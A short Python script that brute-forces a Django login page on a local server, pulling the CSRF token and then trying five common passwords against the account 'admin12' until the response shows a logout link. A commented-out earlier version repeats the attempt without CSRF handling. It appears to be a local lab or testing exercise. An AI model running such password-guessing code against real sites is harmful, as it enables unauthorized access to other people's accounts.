import requests
from bs4 import BeautifulSoup

url = "http://127.0.0.1:8000/login/"

passwords = [
    "123456",
    "password",
    "admin",
    "admin123",
    "test123"
]

session = requests.Session()

# get login page
r = session.get(url)

# parse csrf token
soup = BeautifulSoup(r.text, "html.parser")
csrf = soup.find("input", {"name": "csrfmiddlewaretoken"})["value"]

for password in passwords:

    data = {
        "username": "admin12",
        "password": password,
        "csrfmiddlewaretoken": csrf
    }

    headers = {
        "Referer": url
    }

    r = session.post(url, data=data, headers=headers)

    print(password, r.status_code)

    if "logout" in r.text.lower():
        print("Password found:", password)
        break




# import requests

# url = "http://127.0.0.1:8000/login/"

# passwords = [
#     "123456",
#     "password",
#     "admin",
#     "admin123",
#     "test123"
# ]

# for password in passwords:

#     data = {
#         "username": "admin12",
#         "password": password
#     }

#     r = requests.post(url, data=data)

#     print(password, "->", r.text)

#     if "Logged in" in r.text:
#         print("Password found:", password)
#         break



